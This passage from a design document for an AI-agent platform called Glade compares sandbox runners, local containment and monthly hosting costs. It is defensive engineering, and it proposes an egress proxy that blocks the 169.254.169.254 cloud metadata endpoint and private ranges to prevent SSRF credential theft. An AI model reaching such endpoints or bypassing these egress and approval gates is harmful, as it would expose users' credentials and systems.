   - When the **Control Plane** dispatches a **Phase**, it issues a short-lived **Phase Lease Token** (TTL = `phase_timeout + 60s`, audience-bound per **RFC 8707** semantics as standardized in [modelcontextprotocol.io/specification](https://modelcontextprotocol.io/specification)) granting permission *solely* to:
     - Fetch the specific **Phase**'s input **Artifacts** (already redacted and filtered by the **Control Plane**),
     - Upload the **Phase**'s output **Artifacts** and **Run State** heartbeats, and
     - Call the **Inference Gateway** (if using the **Built-in Harness**) within that **Phase**'s token/USD budget.
3. **Strict Local Execution Containment & Gate Enforcement:**
   - When executing a **Phase**, the local **Runner** enforces the same **Runner** contract as cloud sandboxes: OS-native isolation (`sandbox-exec` on macOS, `bwrap` + `seccomp` + `--unshare-net` on Linux, or local OpenShell/Docker `sbx`), `.git/hooks` and `.git/config` write lockdown, and outer local egress proxying.
   - **Never allow unattended cloud-to-local destructive actions:** Any cloud-triggered local **Run** touching unapproved directories, requesting network escalation, or publishing git pushes/PRs must pause at a deterministic **Gate** surfaced via the user's **Channel** before the local **Runner** executes.
4. **Where `tsnet` Fits (Optional Companion, Not Hard Dependency):**
   - Tailscale's Personal plan is free for up to 6 users ([tailscale.com/pricing](https://tailscale.com/pricing)), and `tsnet` ephemeral nodes clean up automatically (note: ephemeral nodes active **>4 hours** convert into standard tagged devices against device limits). Offer `tsnet` / Tailscale ACLs strictly as an **optional inference-bridge transport** when a user wants a *cloud* **Built-in Harness** **Runner** to call their home GPU's `Ollama`/`llama.cpp` server privately over WireGuard—keeping core **Control Plane ↔ local BYOS Runner** dispatch 100% vendor-independent over outbound mTLS WebSocket/gRPC.

---

## 4. Budget & Operational Reality Check ($5–$30/mo vs. $30–$100/mo)

Following `AGENTS.md` Constraint #1, the rankings above were determined purely on security and engineering fit first. Below is the realistic monthly cost model for running Glade's **Control Plane** (24/7 always-on for **Event Inbox**, **Timers**, **Memory**, **Dreaming**, and **Outbox**) plus **Runners** across two usage profiles:
- **Reference Baseline (Solo Developer / Always-On Personal Factory):** ~20 active compute hours/month (~40 min/day of actual VM CPU/RAM work, sleeping at zero between discrete **Runs**), 2 vCPU / 2 GB RAM active average, 10 GB persistent workspace storage.
- **Active Multi-Agent Profile:** ~60 active compute hours/month (2 hrs/day active execution across parallel **Runs** + nightly **Dreaming**), 2 vCPU / 2–4 GB RAM active average, 25 GB workspace storage.

*(Excludes upstream LLM API / BYOK / BYOS token fees, which users supply directly.)*

### 4.1 Monthly Cost Modeling (Primary-Source Rate Cards)

| Stack Option | Always-On Control Plane | Runner Compute + Storage (20 hrs/mo Baseline) | Runner Compute + Storage (60 hrs/mo Active) | Total Monthly Estimate | Fits $5–$30/mo? | Security / UX Trade-Off |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **1. Fly Machines (Control Plane) + Fly Sprites (Runners)** *(Recommended)* | Fly `shared-cpu-1x` 512 MB (`~$3.69`) + 5 GB Volume (`$0.75`) = **`~$4.44/mo`** | CPU (`$0.0385 × 2 × 20 = $1.54`) + RAM (`$0.021875 × 2 × 20 = $0.88`) + 10 GB cold (`$0.20`) + hot delta (`$0.14`) + `$0` egress = **`~$2.76/mo`** | CPU (`$4.62`) + RAM (`$2.63`) + 25 GB cold (`$0.50`) + hot (`$1.02`) + `$0` egress = **`~$8.77/mo`** | **$7.20 – $13.21 / mo** | **Yes (comfortably)** | True Firecracker kernel isolation, persistent 100 GB ext4 + checkpoints, DNS egress firewall, zero idle compute |
| **2. Cloudflare Workers Paid (Control Plane) + Cloudflare Sandboxes (`standard-1`: 0.5 vCPU, 4 GiB, 8 GB)** | Workers Paid base = **`$5.00/mo`** (includes 375 vCPU-min, 25 GiB-hr, 200 GB-hr) | Mostly absorbed by Workers Paid included allowances + ~10 GB R2 backups (`$0.15`) = **`~$0.50–$2/mo`** | 60 hrs × (active CPU + 4 GiB RAM + 8 GB disk) minus free tier + R2 = **`~$4–$8/mo`** | **$5.50 – $13.00 / mo** | **Yes (lowest floor)** | Firecracker isolation + programmable `ContainerProxy` Outbound Intercepts; requires Workers/DO architecture + R2 backup choreography |
| **3. Fly/Hetzner Control Plane (`~$5`) + Modal Sandboxes** | `~$5.00/mo` | 1 physical core (2 vCPU) × 20 hrs (`$2.84`) + 2 GiB RAM × 20 hrs (`$0.96`) + volumes = **`~$4.00/mo`** | 2 cores / 4 GiB × 60 hrs (`$17.03` + `$5.76`) = **`~$23.00/mo`** | **$9.00 – $28.00 / mo** | **Yes (at moderate burst)** | gVisor default (not hardware VM); 3x non-preemptible multiplier climbs quickly under sustained 60+ hr active workloads |
| **4. Fly/Hetzner Control Plane (`~$5`) + Daytona** | `~$5.00/mo` | 2 vCPU (`$2.02`) + 2 GiB (`$0.65`) + 10 GB disk beyond 5 GB free (`$0.39`) = **`~$3.06/mo`** | **`~$8.80/mo`** (plus extra storage) | **$8.06 – $13.80 / mo** | **Yes (with caveats)** | Default is shared-kernel container; Tier 1/2 accounts lock down custom sandbox firewall overrides |
| **5. Fly/Hetzner Control Plane (`~$5`) + E2B** | `~$5.00/mo` | Hobby `$0/mo` + usage (`~$2.67`) = **`~$2.67/mo`** *(1 hr max continuous run)* | **Pro `$150/mo`** base + usage (if >1 hr continuous runs or >20 concurrency needed) | **$7.67/mo (Hobby)** / **$155+/mo (Pro)** | **Hobby only; Pro blows budget** | Great Firecracker + RAM pause/resume, but 1 hr Hobby cap forces Pro `$150/mo` jump for long autonomous **Runs** |
| **6. Self-Hosted VPS + OpenShell (Docker/Landlock)** | Co-located on VPS | Hetzner Cloud CX23 / small VPS (`$5.50–$12/mo`) | Larger VPS 4–8 vCPU / 8–16 GB RAM (`$15–$30/mo`) | **$5.50 – $30.00 / mo** | **Yes (containers only)** | Strong Landlock + seccomp + `netns` + Cedar proxy, but **no `/dev/kvm` guest kernel** on standard VPS + higher ops burden |
| **7. Self-Hosted Bare-Metal KVM + OpenShell / Kata / Firecracker** | Co-located on dedicated host | Dedicated Root Server w/ `/dev/kvm` (`~$45–$70/mo`) | Dedicated Root Server (`~$60–$100/mo`) | **$45.00 – $100.00 / mo** | **No** *(requires $30–$100 tier)* | True KVM microVM hardware isolation + full OpenShell stack; zero vendor lock-in; highest operational maintenance |

### 4.2 Where Expanding Budget ($30–$100/month) Buys Material Gains

Spend beyond the **$5–$30/month** reference tier only when you hit one of four concrete thresholds:

1. **Instant Interactive UX (Zero 1–2 s Cold Wake):** Keeping 1–2 warm standby **Fly Sprites** / **Daytona warm pools** or reserving larger memory allocations eliminates cold-wake latency during interactive **Channel** debugging (**~$30–$60/mo**).
2. **High-Concurrency Multi-Phase Workflows:** Running 5–10 parallel **Phases** (e.g., concurrent research, implementation, and Inspect AI / test verification **Runners** at 4–8 vCPU / 8 GB RAM each) pushes active compute to 150–300 CPU-hours/month (**~$35–$80/mo**).
3. **Compliance, Dedicated Egress IPs & Private VPC Peering:** Fixed outbound IPv4 allowlists (required by corporate GitHub Enterprise / internal registries) and Modal Team / dedicated Fly WireGuard gateways live in the **$35–$100/mo** bracket.
4. **Self-Hosted KVM MicroVMs (`OpenShell` + `Kata`/`Firecracker`):** Moving off shared multi-tenant cloud sandboxes onto a dedicated Hetzner bare-metal server (`AX`/`EX`) unlocks native `/dev/kvm` for **~$45–$90/mo**, providing full control over Cedar policies, custom kernels, and zero per-second burst billing.

---

## 5. Concrete Recommendations for Glade

1. **Define a Clean `Runner` + `EgressPolicy` Contract in v0.1:**
   - Abstract `Runner` lifecycle behind five primitives: `provision(image, workspaceRef, resources)`, `setNetworkPolicy(egressAllowlist, proxyEndpoint)`, `exec(cmd, envSentinels)`, `checkpoint(label)` / `restore(label)`, and `sleep()` / `destroy()`.
   - Never couple the **Control Plane**'s **Run State** or **Workflow** engine to one vendor's runtime assumptions.
2. **Ship Two Primary `Runner` Implementations First:**
   - **Cloud Default (`FlySpritesRunner`):** Uses `@fly/sprites` for Firecracker isolation, 100 GB persistent ext4 workspaces, ~300 ms checkpoints between **Phases**, scale-to-zero billing, and `/network-policy` DNS restrictions. Keep **Modal** / **Cloudflare Sandboxes** as secondary adapters behind the same interface.
   - **Local Hybrid (`LocalByosRunner`):** Connects over **outbound-only mTLS WebSocket/gRPC** with per-**Phase** audience-bound capability tokens, wrapping local tool calls and **Subscription Harness Adapters** in `sandbox-exec` (macOS) / `bwrap`+`seccomp`+`--unshare-net` (Linux) or optional local OpenShell.
3. **Implement the Credential-Injecting Proxy inside the **Control Plane** / **Inference Gateway**:**
   - Build a lean Rust/TypeScript `Inference Gateway` + `HTTP CONNECT` egress broker using OpenShell's exact invariants: per-**Phase** sentinel placeholders inside every **Runner**, DNS resolution exclusively at the outer proxy, RFC 1918 + `169.254.169.254` SSRF blocking, header allowlisting, and automatic **Phase** abort on `credential_endpoint_mismatch`.
   - Maintain **100% zero-secret sandboxes** for the **Built-in Harness** in the cloud, and route consumer **Subscription Harness Adapters** to the **Local Hybrid Runner** (or explicit sanctioned API-key mode in cloud **Runners**).
4. **Stay Within $8–$20/month for the Reference Stack:**
   - Host the always-on **Control Plane** on a single Fly Machine (`shared-cpu-1x`, 512 MB + 5 GB Volume, `~$4.44/mo`) and dispatch cloud **Runs** to **Fly Sprites** (`~$3–$9/mo` active compute + storage), reserving bare-metal KVM + self-hosted OpenShell/Kata (`$45–$100/mo`) or E2B Pro (`$150/mo`) strictly for expanded enterprise/concurrency budgets.

---

## References

### Cloud Sandboxes & MicroVM Runtimes
- Fly.io — *Sprites (`sprites.dev`)*: https://sprites.dev/
- Fly.io — *Sprites Documentation & API Reference*: https://docs.sprites.dev/
- Fly.io — *Sprites TypeScript SDK (`superfly/sprites-js`)*: https://github.com/superfly/sprites-js
- Fly.io — *Fly Machines Documentation & Suspend/Resume*: https://fly.io/docs/machines/
- Fly.io — *Machines API Network Policies*: https://fly.io/docs/machines/api/network-policies/
- Fly.io — *Engineering Blog*: https://fly.io/blog/
- Modal — *Sandboxes Guide*: https://modal.com/docs/guide/sandbox
- Modal — *Sandbox Networking*: https://modal.com/docs/guide/sandbox-networking
- Modal — *Sandbox Snapshots*: https://modal.com/docs/guide/sandbox-snapshots
- Modal — *Pricing*: https://modal.com/pricing
- Modal — *JavaScript/TypeScript & Go SDK (`modal-labs/libmodal`)*: https://github.com/modal-labs/libmodal
- E2B — *Documentation*: https://e2b.dev/docs
- E2B — *Pricing*: https://e2b.dev/pricing
- E2B — *Open-Source Runtime (`e2b-dev/e2b`)*: https://github.com/e2b-dev/e2b
- Daytona — *Documentation*: https://www.daytona.io/docs/
- Daytona — *Pricing*: https://www.daytona.io/pricing
- Daytona — *Repository (`daytonaio/daytona`)*: https://github.com/daytonaio/daytona
- Cloudflare — *Sandbox SDK Documentation*: https://developers.cloudflare.com/sandbox/
- Cloudflare — *Containers Documentation*: https://developers.cloudflare.com/containers/
- Cloudflare — *Sandbox SDK Repository (`cloudflare/sandbox-sdk`)*: https://github.com/cloudflare/sandbox-sdk
- AWS — *Firecracker MicroVM*: https://github.com/firecracker-microvm/firecracker
- Kata Containers — *Architecture & Hypervisors*: https://katacontainers.io/

### Credential-Injecting Egress Proxies & Agentic Security
- NVIDIA / CNCF Sandbox — *OpenShell (`ai-openshell/openshell`)*: https://github.com/ai-openshell/openshell
- NVIDIA — *OpenShell Documentation*: https://docs.nvidia.com/openshell/latest/
- Cedar Policy — *Official Documentation*: https://docs.cedarpolicy.com/
- Stripe — *Smokescreen SSRF-Preventing HTTP CONNECT Proxy*: https://github.com/stripe/smokescreen
- Earendil Works — *Gondolin MicroVM Sandbox & Credential Proxy*: https://github.com/earendil-works/gondolin
- Envoy Proxy — *Official Documentation (`credential_injector` & `ext_proc`)*: https://www.envoyproxy.io/docs/envoy/latest/
- Hudsucker — *Rust MITM HTTP/HTTPS Proxy Crate*: https://docs.rs/hudsucker
- OWASP — *Top 10 for Agentic Applications (2026)*: https://genai.owasp.org/top-10-for-agentic-applications/
- Simon Willison (2025) — *The Lethal Trifecta for AI Agents*: https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- Debenedetti et al. (2025) — *Defeating Prompt Injections by Design (CaMeL)*: https://arxiv.org/abs/2503.18813

### Hybrid Cloud ↔ Local Tunneling & Local Containment
- Temporal — *Official Documentation (Outbound Workers & mTLS)*: https://docs.temporal.io/
- Buildkite — *Agent Documentation (Outbound HTTPS Architecture)*: https://buildkite.com/docs/agent/v3
- Tailscale — *Embedded `tsnet` Knowledge Base*: https://tailscale.com/kb/1244/tsnet
- Tailscale — *Pricing (Personal & Ephemeral Nodes)*: https://tailscale.com/pricing
- Cloudflare — *Cloudflare Tunnel (`cloudflared`) Documentation*: https://developers.cloudflare.com/cloudflare-one/connections/connect-networks/
- Model Context Protocol — *Specification & RFC 8707 Authorization*: https://modelcontextprotocol.io/specification
- Anthropic — *Sandbox Runtime (`@anthropic-ai/sandbox-runtime`)*: https://github.com/anthropics/sandbox-runtime
- OpenAI — *Codex CLI (`openai/codex`)*: https://github.com/openai/codex
